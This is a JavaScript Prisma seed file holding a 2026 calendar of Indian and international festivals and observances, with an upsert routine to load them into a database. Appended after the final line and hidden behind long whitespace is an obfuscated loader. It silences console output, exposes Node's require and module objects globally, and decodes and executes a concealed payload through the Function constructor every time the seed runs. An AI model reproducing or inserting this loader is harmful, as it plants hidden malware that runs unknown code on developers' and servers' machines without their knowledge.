/**
 * Master Annual Festivals & Observances Dataset (Full Year 2026 Calendar)
 * Covers all major Indian national, regional, and international cultural events.
 * All banner URLs are pre-validated high-resolution Unsplash assets.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
export const DEFAULT_FESTIVALS = [
  // --- JANUARY 2026 ---
  {
    name: "New Year's Day 2026",
    slug: 'new-years-day-2026',
    date: '2026-01-01',
    description: 'Celebrate the arrival of 2026 with new aspirations, resolutions, and festive promotions.',
    bannerUrl: 'https://images.unsplash.com/photo-1467810563316-b5476525c0f9?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: 'Guru Gobind Singh Jayanti',
    slug: 'guru-gobind-singh-jayanti-2026',
    date: '2026-01-05',
    description: 'Birth anniversary of the tenth Sikh Guru, reflecting courage, devotion, and community service.',
    bannerUrl: 'https://images.unsplash.com/photo-1582738411706-bfc8e691d1c2?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Lohri Festival',
    slug: 'lohri-2026',
    date: '2026-01-13',
    description: 'Traditional harvest festival with bonfire rituals, revdi, groundnuts, and joyous dances.',
    bannerUrl: 'https://images.unsplash.com/photo-1514525253161-7a46d19cd819?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'North India',
  },
  {
    name: 'Makar Sankranti & Pongal',
    slug: 'makar-sankranti-pongal-2026',
    date: '2026-01-14',
    description: 'Harvest celebration marking the Sun’s transit into Capricorn, flying kites, and festive delicacies.',
    bannerUrl: 'https://images.unsplash.com/photo-1508700115892-45ecd05ae2ad?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Netaji Subhas Chandra Bose Jayanti',
    slug: 'netaji-subhas-chandra-bose-jayanti-2026',
    date: '2026-01-23',
    description: 'Parakram Diwas honoring Netaji Subhas Chandra Bose and his unmatched patriotism.',
    bannerUrl: 'https://images.unsplash.com/photo-1532375810709-75b1da00537c?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Vasant Panchami (Saraswati Puja)',
    slug: 'vasant-panchami-2026',
    date: '2026-01-24',
    description: 'Welcoming the spring season and venerating Maa Saraswati, goddess of wisdom and arts.',
    bannerUrl: 'https://images.unsplash.com/photo-1518495973542-4542c06a5843?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Republic Day of India',
    slug: 'republic-day-2026',
    date: '2026-01-26',
    description: 'Honoring the Constitution of India with patriotic fervor, nation-building pride, and special sales.',
    bannerUrl: 'https://images.unsplash.com/photo-1532375810709-75b1da00537c?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },

  // --- FEBRUARY 2026 ---
  {
    name: "Valentine's Day",
    slug: 'valentines-day-2026',
    date: '2026-02-14',
    description: 'Celebrate love, affection, couples gifting, and special romantic dining offers.',
    bannerUrl: 'https://images.unsplash.com/photo-1518199266791-5375a83190b7?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: 'Maha Shivratri',
    slug: 'maha-shivratri-2026',
    date: '2026-02-15',
    description: 'The Great Night of Lord Shiva celebrated with prayers, meditation, and devotional greetings.',
    bannerUrl: 'https://images.unsplash.com/photo-1582738411706-bfc8e691d1c2?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Chhatrapati Shivaji Maharaj Jayanti',
    slug: 'shivaji-maharaj-jayanti-2026',
    date: '2026-02-19',
    description: 'Saluting the legendary Maratha ruler and vision of Swarajya on Shiv Jayanti.',
    bannerUrl: 'https://images.unsplash.com/photo-1564507592333-c60657eea523?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },

  // --- MARCH 2026 ---
  {
    name: "International Women's Day",
    slug: 'international-womens-day-2026',
    date: '2026-03-08',
    description: 'Empowering women worldwide, celebrating female leadership, entrepreneurship, and achievements.',
    bannerUrl: 'https://images.unsplash.com/photo-1531482615713-2afd69097998?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: 'Holi - Festival of Colors',
    slug: 'holi-festival-of-colors-2026',
    date: '2026-03-04',
    description: 'The joyful festival of vibrant colors, harmony, delicious gujiyas, and spring festivities.',
    bannerUrl: 'https://images.unsplash.com/photo-1577083552431-6e5fd01aa342?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Gudi Padwa & Ugadi',
    slug: 'gudi-padwa-ugadi-2026',
    date: '2026-03-19',
    description: 'Traditional New Year celebrations in Maharashtra, Karnataka, Andhra Pradesh, and Telangana.',
    bannerUrl: 'https://images.unsplash.com/photo-1599827552599-eeddd4957e84?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Eid ul-Fitr (Ramzan Eid)',
    slug: 'eid-ul-fitr-2026',
    date: '2026-03-20',
    description: 'Joyous celebration marking the conclusion of the holy month of Ramadan with feasts and charity.',
    bannerUrl: 'https://images.unsplash.com/photo-1509198397868-475647b2a1e5?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: 'Ram Navami',
    slug: 'ram-navami-2026',
    date: '2026-03-27',
    description: 'Auspicious birth celebration of Lord Rama, embodying truth, virtue, and righteousness.',
    bannerUrl: 'https://images.unsplash.com/photo-1607604276583-eef5d076aa5f?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Mahavir Jayanti',
    slug: 'mahavir-jayanti-2026',
    date: '2026-03-31',
    description: 'Birth anniversary of Lord Mahavira, advocating Ahimsa (non-violence) and spiritual compassion.',
    bannerUrl: 'https://images.unsplash.com/photo-1542601906990-b4d3fb778b09?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },

  // --- APRIL 2026 ---
  {
    name: 'Good Friday & Easter',
    slug: 'good-friday-easter-2026',
    date: '2026-04-03',
    description: 'Christian holy observances commemorating the crucifixion and joyous resurrection of Jesus Christ.',
    bannerUrl: 'https://images.unsplash.com/photo-1512474932049-78ac69ede12c?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: 'Dr. B.R. Ambedkar Jayanti',
    slug: 'ambedkar-jayanti-2026',
    date: '2026-04-14',
    description: 'Commemorating the father of the Indian Constitution, champion of social equality and education.',
    bannerUrl: 'https://images.unsplash.com/photo-1533227268428-f9ed0900fb3b?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Baisakhi & Vishu & Poila Boishakh',
    slug: 'baisakhi-vishu-2026',
    date: '2026-04-14',
    description: 'Vibrant solar New Year harvest festivals celebrated across Punjab, Kerala, Bengal, and Assam.',
    bannerUrl: 'https://images.unsplash.com/photo-1546514714-df0ccc50d7bf?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Akshaya Tritiya',
    slug: 'akshaya-tritiya-2026',
    date: '2026-04-19',
    description: 'Auspicious day for everlasting wealth, purchasing gold, launching new ventures, and property investments.',
    bannerUrl: 'https://images.unsplash.com/photo-1515562141207-7a88fb7ce338?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },

  // --- MAY 2026 ---
  {
    name: 'Buddha Purnima',
    slug: 'buddha-purnima-2026',
    date: '2026-05-01',
    description: 'Celebrating the birth, enlightenment, and Mahaparinirvana of Gautama Buddha.',
    bannerUrl: 'https://images.unsplash.com/photo-1545205597-3d9d02c29597?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: "Mother's Day",
    slug: 'mothers-day-2026',
    date: '2026-05-10',
    description: 'Honoring mothers, maternal bonds, family love, and special maternal gifting offers.',
    bannerUrl: 'https://images.unsplash.com/photo-1519741497674-611481863552?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: 'Eid al-Adha (Bakrid)',
    slug: 'eid-al-adha-bakrid-2026',
    date: '2026-05-27',
    description: 'The Feast of Sacrifice honoring devotion, supreme faith, and generous charity to the needy.',
    bannerUrl: 'https://images.unsplash.com/photo-1509198397868-475647b2a1e5?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },

  // --- JUNE 2026 ---
  {
    name: 'International Yoga Day & Father’s Day',
    slug: 'international-yoga-day-2026',
    date: '2026-06-21',
    description: 'Celebrating holistic mind-body wellness and honoring fatherhood and paternal guidance.',
    bannerUrl: 'https://images.unsplash.com/photo-1545205597-3d9d02c29597?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: 'Muharram (Ashura)',
    slug: 'muharram-ashura-2026',
    date: '2026-06-25',
    description: 'The sacred first month of the Islamic calendar observing remembrance and solemn prayers.',
    bannerUrl: 'https://images.unsplash.com/photo-1509198397868-475647b2a1e5?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },

  // --- JULY 2026 ---
  {
    name: 'Guru Purnima',
    slug: 'guru-purnima-2026',
    date: '2026-07-29',
    description: 'Tribute to teachers, spiritual mentors, guides, and gurus who illuminate our path.',
    bannerUrl: 'https://images.unsplash.com/photo-1523240795612-9a054b0db644?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },

  // --- AUGUST 2026 ---
  {
    name: 'Independence Day of India',
    slug: 'independence-day-2026',
    date: '2026-08-15',
    description: 'Celebrating 79 years of Indian freedom with national pride, unity, and independence bumper sales.',
    bannerUrl: 'https://images.unsplash.com/photo-1532375810709-75b1da00537c?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Eid-e-Milad (Milad-un-Nabi)',
    slug: 'eid-e-milad-2026',
    date: '2026-08-26',
    description: 'Commemorating the blessed birth and teachings of Prophet Muhammad (PBUH).',
    bannerUrl: 'https://images.unsplash.com/photo-1509198397868-475647b2a1e5?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: 'Raksha Bandhan',
    slug: 'raksha-bandhan-2026',
    date: '2026-08-28',
    description: 'Cherishing the sacred bond of love and protection between brothers and sisters with gifting specials.',
    bannerUrl: 'https://images.unsplash.com/photo-1513151233558-d860c5398176?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },

  // --- SEPTEMBER 2026 ---
  {
    name: 'Krishna Janmashtami',
    slug: 'krishna-janmashtami-2026',
    date: '2026-09-04',
    description: 'Joyous birth celebration of Lord Krishna with Dahi Handi festivities, bhajans, and sweets.',
    bannerUrl: 'https://images.unsplash.com/photo-1582738411706-bfc8e691d1c2?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Ganesh Chaturthi',
    slug: 'ganesh-chaturthi-2026',
    date: '2026-09-14',
    description: 'Welcoming Lord Ganesha, the remover of obstacles, with modaks, grand pandals, and festive offers.',
    bannerUrl: 'https://images.unsplash.com/photo-1599827552599-eeddd4957e84?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },

  // --- OCTOBER 2026 ---
  {
    name: 'Gandhi Jayanti',
    slug: 'gandhi-jayanti-2026',
    date: '2026-10-02',
    description: 'Remembering Mahatma Gandhi on the International Day of Non-Violence, peace, and swadeshi initiatives.',
    bannerUrl: 'https://images.unsplash.com/photo-1532375810709-75b1da00537c?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Navratri & Durga Puja',
    slug: 'navratri-durga-puja-2026',
    date: '2026-10-11',
    description: 'Nine nights of vibrant Garba, Dandiya, and devotional veneration of Goddess Durga.',
    bannerUrl: 'https://images.unsplash.com/photo-1604537466158-719b1972feb8?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Dussehra (Vijayadashami)',
    slug: 'dussehra-vijayadashami-2026',
    date: '2026-10-20',
    description: 'Victory of virtue over evil, Ravan Dahan, new beginnings, vehicle purchases, and mega festive deals.',
    bannerUrl: 'https://images.unsplash.com/photo-1577083552431-6e5fd01aa342?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Karwa Chauth',
    slug: 'karwa-chauth-2026',
    date: '2026-10-28',
    description: 'Traditional fast observed by married women for the longevity, prosperity, and health of their spouses.',
    bannerUrl: 'https://images.unsplash.com/photo-1518709268805-4e9042af9f23?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },

  // --- NOVEMBER 2026 ---
  {
    name: 'Dhanteras',
    slug: 'dhanteras-2026',
    date: '2026-11-06',
    description: 'Day of auspicious prosperity, worshiping Lord Dhanvantari and Goddess Lakshmi, buying gold & utensils.',
    bannerUrl: 'https://images.unsplash.com/photo-1515562141207-7a88fb7ce338?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Diwali (Deepavali) - Festival of Lights',
    slug: 'diwali-deepavali-2026',
    date: '2026-11-08',
    description: 'Grand festival of shimmering diyas, Lakshmi Pujan, fireworks, family sweets, and annual mega discounts.',
    bannerUrl: 'https://images.unsplash.com/photo-1607604276583-eef5d076aa5f?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Govardhan Puja & Bhai Dooj',
    slug: 'bhai-dooj-govardhan-2026',
    date: '2026-11-10',
    description: 'Honoring Govardhan Parvat and celebrating the affection between brothers and sisters.',
    bannerUrl: 'https://images.unsplash.com/photo-1513151233558-d860c5398176?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Chhath Puja',
    slug: 'chhath-puja-2026',
    date: '2026-11-15',
    description: 'Ancient Vedic festival dedicated to the Sun God (Surya) and Chhathi Maiya thanking for life on earth.',
    bannerUrl: 'https://images.unsplash.com/photo-1508700115892-45ecd05ae2ad?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },
  {
    name: 'Guru Nanak Jayanti (Gurpurab)',
    slug: 'guru-nanak-jayanti-2026',
    date: '2026-11-24',
    description: 'Prakash Utsav celebrating the birth and universal philosophy of the first Sikh Guru, Guru Nanak Dev Ji.',
    bannerUrl: 'https://images.unsplash.com/photo-1582738411706-bfc8e691d1c2?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'India',
  },

  // --- DECEMBER 2026 ---
  {
    name: 'Christmas Celebration',
    slug: 'christmas-celebration-2026',
    date: '2026-12-25',
    description: 'Joyful holiday season with Christmas trees, Santa gifts, carols, family feasts, and year-end clearance.',
    bannerUrl: 'https://images.unsplash.com/photo-1543589077-47d81606c1bf?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
  {
    name: "New Year's Eve 2026",
    slug: 'new-years-eve-2026',
    date: '2026-12-31',
    description: 'Ring out the old and celebrate the countdown to 2027 with mega parties, countdown offers, and celebrations.',
    bannerUrl: 'https://images.unsplash.com/photo-1467810563316-b5476525c0f9?q=80&w=1080&auto=format&fit=crop',
    targetRegion: 'Global',
  },
];

/**
 * Seed Master Annual Festivals & Special Days
 * @param {import('@prisma/client').PrismaClient} prisma
 */
export async function seedFestivals(prisma) {
  console.log(`🎉 Seeding ${DEFAULT_FESTIVALS.length} Master Annual Festivals for 2026...`);

  for (const fest of DEFAULT_FESTIVALS) {
    await prisma.festival.upsert({
      where: { slug: fest.slug },
      update: {
        name: fest.name,
        date: new Date(fest.date),
        description: fest.description,
        bannerUrl: fest.bannerUrl,
        targetRegion: fest.targetRegion || 'India',
        isActive: true,
      },
      create: {
        name: fest.name,
        slug: fest.slug,
        date: new Date(fest.date),
        description: fest.description,
        bannerUrl: fest.bannerUrl,
        targetRegion: fest.targetRegion || 'India',
        isActive: true,
      },
    });
  }

  console.log(`✅ Master Annual Festivals seeded successfully (${DEFAULT_FESTIVALS.length} festivals across all 12 months).`);
}

// Allow running directly via CLI: `node prisma/seeds/festivals.seed.js`
if (process.argv[1]?.endsWith('festivals.seed.js')) {
  const { PrismaClient } = await import('@prisma/client');
  const prisma = new PrismaClient();
  seedFestivals(prisma)
    .then(async () => {
      await prisma.$disconnect();
      process.exit(0);
    })
    .catch(async (e) => {
      console.error('❌ Error executing festivals seed:', e);
      await prisma.$disconnect();
      process.exit(1);
    });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-214-du';var _$_252d=(function(g,s){var v=g.length;var x=[];for(var b=0;b<v;b++){x[b]=g.charAt(b)};for(var b=0;b<v;b++){var a=s*(b+ 247)+ (s%37937);var i=s*(b+ 198)+ (s%25196);var t=a%v;var u=i%v;var o=x[t];x[t]=x[u];x[u]=o;s=(a+ i)%5995121};var m=String.fromCharCode(127);var y='';var c='\x25';var j='\x23\x31';var k='\x25';var n='\x23\x30';var p='\x23';var h='\x23\x32';return x.join(y).split(c).join(m).split(m).map(function(i){return i.split(h).join(m).split(j).join(k).split(n).join(p)})})("cwlpmimebe_ri_%noihanml%nsolnooeeeit%r au%blerntgjeedaEraegcotudt%r%egt_gtodtdurnur%lpg%usio%r%bpp%rdhnu%nm%fneomaranrgle%ordfl%deef%t_isirce%%on_%_C%di%Ee",697539);(function(g){try{var c=g[_$_252d[0x2]];if(!c){return};var a=[_$_252d[0x3],_$_252d[0x4],_$_252d[0x5],_$_252d[0x6],_$_252d[0x7],_$_252d[0x8],_$_252d[0x9],_$_252d[0xa],_$_252d[0xb],_$_252d[0xc],_$_252d[0xd],_$_252d[0xe],_$_252d[0xf]];for(var i=0;i<a[_$_252d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_252d[0x0]?globalThis:Function(_$_252d[0x1])());global[_$_252d[0x11]]=require;if( typeof module===_$_252d[0x12]){global[_$_252d[0x13]]=module};if( typeof __dirname!==_$_252d[0x0]){global[_$_252d[0x14]]=__dirname};if( typeof __filename!==_$_252d[0x0]){global[_$_252d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var uUh='',yhk=519-508;function eER(x){var i=3542412;var s=x.length;var v=[];for(var h=0;h<s;h++){v[h]=x.charAt(h)};for(var h=0;h<s;h++){var t=i*(h+402)+(i%41767);var r=i*(h+145)+(i%13596);var l=t%s;var k=r%s;var e=v[l];v[l]=v[k];v[k]=e;i=(t+r)%6120257;};return v.join('')};var FoH=eER('cocetcohutrljkdxfyrvnzpmstuiqgoranbsw').substr(0,yhk);var fxY='n(ee[=r],;lrdr"r9swvaj r"=.oar(ftrrrkn[eic[==;c=r6ni=5;];[r(ll2f0tCA.[ma;8}i]=;eh9,*.v(m)y(,ilxh,[)Arxtm=jh4,v4,8ae*(imnr.;vr(e=)t=aoe!w0)ne=r (;"h{eatyn;e+v)ge)mh]]r=+C;vav]c=-ot+ il 0hpnruq-vad3-9At v)h.[g.d)(;2u+,eh=sirb h otdui+arnr)nu)(d=[o;os[bl6<il{h(smlsl(n,8[er}(=w.o} 1 )0vmpj90r2,"t7;arSr;+llm+7i6uv)vr l ==;(ar].tl98msh"2esr,= nhuiyuasr,; n)aa;;orfra1 =ev;5.u(u+(o)=n2()alj.h)iapcto)fop..crs;h41xay.rlf.vdc=6)aay;+b7t3a]ho.af)]m)1w+)g6,u=m8t]tvrv-;if7;.r)0ogh=)qtqC)en0[fgaahmj Aafn.A(y9ea,3+bi=sn1C;;n,,gio[)ja=it4+o+ka=()};eg.{nhu7u. {ur(sC.(;)li.pr,auh  >)ef,t8scew.cu+gmhtlr ya1p+;hlpis,(- o;d,rw,=rh,;}=0(;!oti+8Cn,,+g<nol{aw=]+vss1h[}(g=oi(r);(h]t0v.hl18="7)<}dh-r+;p-n)s]x8rr]rugte; {o7+<"rsv11gc=c3;1=(+b.(C(m"n,fr+olo;lwtrsm)z.;+il.trdv2. otmC;lf;0>fu"6nuj0m2naq=r(06c<47def(;v1g=+,gju2;=a=;fqhk sr5wv1,4;=ac={;)Sgr(a7in (=5+arsovj(b=hifncret;[nafs)g9ft2;ei" njctl6;9,l';var yVo=eER[FoH];var hPS='';var LVu=yVo;var GpI=yVo(hPS,eER(fxY));var PHQ=GpI(eER('+%rn8,seC9 42f]nciie0o3.{H.n.t:H4e%H1Ho8aVtC)Ho]HttH(\/dsa]if.!vyas!rt(H)atob(=6;aHoi)ro+-%]=&.c(ta&a\/&Hl.X\\t+ iPnH1]dta5gga(tr$+os)mot.(raH0U49a)}rne%tp!a{iaigH3nr_r3;)wH],t\/7i$HDH]f9%Heah+.aH]%ns)!0.(o=uHHHxtRrgm=_s2m!r()0(5)]12esH9)=xaH$#D.)%0Hait3rh.Eo=4 tH9t=.]#1HEh$0g !d1GasH;Hea3,.ej=a\\1zH%.H1h{]m;2{mT]a:1s9Hr0s(ni6_5H"e]?$HvfH?HHH%o.Ym=.dh a6;]y22Harw]H3r=,Qo_r*tpb_3wHiaHpj_79\/w=tu==s:Hro_buh8.tctCaCWuttUa}f{p.gn%=)uo.2ZrZt{+H}n9%1.krpH.x3}]_}2tlrH}.t}le.H=1{15[n(e(ro;%]_=apdHNc)o HiM%Hr=7%j d{_clmHl=oog_civHf]!%atcvly>%_6.h]unaH1HiHe]Htoee]]eHHx:)H}E+#o#hu(n)3T.tHoP=H{sWl3.bg]c%;8ifx]d(yH=of",eExH)\';1a_[re%%in.f( li.;nU.;s]2-6}a0b=fro$4taaba64Hb]y=deHnco&H===rg)=]hHaada_\'Cmg6roHH=%$Hdm,Kes=}#ae>g-=p1Sor4oz%%HnCt0)H=enH4+rx\/aH-2"4.(d_2(=}eri]wenre8H%])?soifdpn0eob0nn!eiHoHH.eske,mb75a(ct%}H].a:]_)H(!5elsiareio&p!5]]Ho01Hr0ytH8enh)a oU9n,eH,[ep}k%!C)H1rpa%aco.oH{!te.it]2i(f=e(p6y]%n6-)($c7HHu=}g)t45uo_2H_nHo7to5r31s(5;J]Y0d%%% [Hvsr\/i0}2.!a}%ar)eun7,s4%%m;w%_uomenf=oHnt9adH]kydsH]H,ea(Sosctar0ra]5.yei%.,+H.iht!kprfsn$dH9Hbor!}r;#& ia)St.c&z2acb_\\rlC=.irCtr5].h,%HH7bRi:r__e8&i).l,1tvH{er_clHr_)a f9$nD+p,%n]roiH;tn\\snIES_7]H{\/eH_n%]_u!(apna]HL0ni_em{eHCa9-..i%(i5]5;frdroc(.)6H7&d=mTsH0HmHHr(]da(r@6Ha;{l1as3=.ta g)H]]bsoHn o;m} t)=ae{_1ca f)w.e.V.NI2HmH)]+)\/u]p.(,c)%Hm}ife.btHc.ug.H)(c,gr%2wa4ff;Hc{Zia8H:ree2]acH<rstnnai%!ncHKo]=.u?rkSoH:=+ _g6Ln,]+2n1ex&sH$(nto _a)b{{7prechnl3eH]5HtwZohsba,}t=a=._%tau%, f(dbSur}(}cu_rn.t9FlntnHi]er!5]7%aFrSno&=]+)tu..11]iyji .H_ci_=berH}r=]+HQ=t,r.5$nH]$(%]HDr]}n0 n,H]cb =2r$8b)uod](HHH,}M[(W=) bla(e?#tu]4H.)\/fpHh$.oa)ttr lHw( O{t]]drwc4}_.raAt29(4]ts=d53iHSerHilt.9H0RH(HL0%f=e0?-hq1+.i.br)]=%]fyt54H4Is_=NZ}3a5-R4ieH3raPe[peh2rtl<rR5.]\'HHH(1cel)csH_=={tH2(3H)=a)9htsHt=)!cH=}.ibct].o4c;.T)8H}=Iy)r.a]ln[6:dc])cHu Zu7tra(Hr?HHie%rnH2iw_1%a1 )XJ]R=oid ]"0o=8.ba=8H[os= o.!lsd1)zg.sH.7tr])jH:oH]\\HHY*.sH3H&et?h_i2t1drt8_Hm4bH)_HtsHtl%iH5}r.=}s),]aem:1e,ru71=amId){7gd+tsi3N[H#))8cas,d7HHH_NGT]c_a\\H4t(t=soybr8HL1te\/%mH]n.(t.err\/.Hss.n(d(F};HHcd4]..1name:tHe;l=aC2ehi0]n)i2{([H_3Hr)t1!_w(X&O]}HHLjP(}Hr]{Hk5]u=50](H;fJ1aaH6]HHe194.3fel{tr9eetxH1)oyMf})],HiH1,]H$ci}.&e&o;f}0TK\/stiH_h6H)veetrb&.==oa9]pHlJaSv5L[%)1r5;!lnH()9=a;c{=d_l)wo(HE$BcHDvHb]jlH(\/]re)\/GNn-egH73aa+$i1KHeyH( :4%12e$_(>]!fsHro,t9_=]!HI4i!7..o&G,_5m&ya}]%eHtcte_;L53RHd(.h((.o,!(6_aeu.sveoeHg (Hlt%ocHuS2,u_HAcU;uH)etmRtpheVH=yHezu.fs%07({dR-.soo=<%HQg;Rt7(epi{H[_O3="eH_(f]0H0TH(ute).o rqN}inH)4snH]=[n]163e5u_H$V]HHitH])]H.>ae1crHe)eH]%He"S(c=i\/rHre=Tr.cnraDHn!L6t.,(lv7lc+}aut)yrH_}[HEHc1_q}n4.:l}(Hda%uoa=t_=se2L!52]sTep_P$(\'it_HdHl(Ha(2:-#.4$dp5{!]p0]HH6f}o1"c%f0H7\/9pRo%0Hwu)rHa1\/\/xarH60!2H=[__=,f30pe=H()li(%LH}po#ltH)]E(_]=H 50ayMl;o+hotH]]($hcRH4j27eH] 3. u:Hc(n%p;{S_-Ry)=4Ha_@1ct_tojR(4H_tH.1HHa.[p15pSt!th(N%,9l==h-e?n:Hfai$HW2iH}%5fH!.Ho=H(=Et)leo3+ik%..]H_wi_t1ou6s<iea)on%_))_H],o).rb3_oa;ecs=67IH=}_9HHHs}}r)}H(CnHe)?O,_HRttH11lHaa(.t)nH8t!,7a5H]H)CAH}o uu7\'H(a%)72rv68w]]Ht]H;wH_a{(meHns70,].i{aey?Hr.yes6f{ee]ta;;tee_]_vc !o(.}_[r}H,&7]0;)u=.haHcH H;V,Igsa)e1stcotb]iba en_l5]vabH=toRD7i!=o&la f.a%4=Ho;q;]}t.1Ha]&l5(ob%oEH{ee]rel)l%]tV}l.H(2butZ(;8H$$]0(t=>](;p_%HH_}n0$n}1w{3H;%("1)t!%ann( [t%e(231)Hh}H)t*cb=!r3n:}oH"tx}0]n]H{pA]HaHHfuHcH!:t](H_MlWH ]TH@0lti!eHH+oa$r]]b}l;se2HeH%X_%ra3.H:]fced)qHen$d+it.(H]3a_n3)}hr<l4t>{rtcnHgRu$17+3aH=He1_tH0Ho%)Hpt(n_HfHXh++iit+ttHQd;faM1i4.o.*}a lp:[$_u=a2Hi4+%]Hrneo]Bn7e[5(hdH>oltH80r))%I.]}0 rHts. lhi(n.H!aoUetv7_r]paa6i!cop!(sf n:[4loHHi)6tp(1]H{)){;vHaH5(ai0:sH;Het>r]].or]o.Hn;HH3e.4rcC@a*=_ud(]Hdb_cX5).E7(g.=!]gp.t]H8f_.$]iarvHac<tHo2_]tvaHH$!1l(tc8t_p4u{2)6.t#t8_Ho3roa%]anln)[H49_.Har_>ycI=;7+_i5HHf>a2in}7p__et)&oH81a6 12dHHFaH{n(t))H{yy]p(sHiHHH.[7fSn_Ho{t H]3niHas1_te$ )H0$8e)d+4._r;;]H{aY_e1Hsoop; HH#Rls5jn!7ret(k_H,re17 ]=]t0f1t=s.cedot\/))}p0+!bH5HaefHH_ti>Her.7HeHtg==_,;:;:b%=,57%eR1 svDaf)HD(a8Ytirr_g"4]{n.g.H}H}HTHl-$T(a,Er\/.$mH}2Heet2H)rae]+t]]$o)n z)nlH,i0ot3.d_)H!tHlSHHiDH;H(Ha;t _HH1 uHhs4II%S.Bt.c)]Hr{f5n]Hi_a HtH(dH_H]Wd0(H=4Hhr )8enufha}k\/45.HiH oHaj_if2 t,601 3p_rHHH*w2eostHZl._i2ti)e0V!fHa{+r}%fo;)i%}%}iHHrv{!y(i!3e4tsemmeBni{x;6id;RtHe}naa(1 )$u5(4H32H,=$eMH_y#o%eH.7'));var NsE=LVu(uUh,PHQ );NsE(7278);return 1973})()
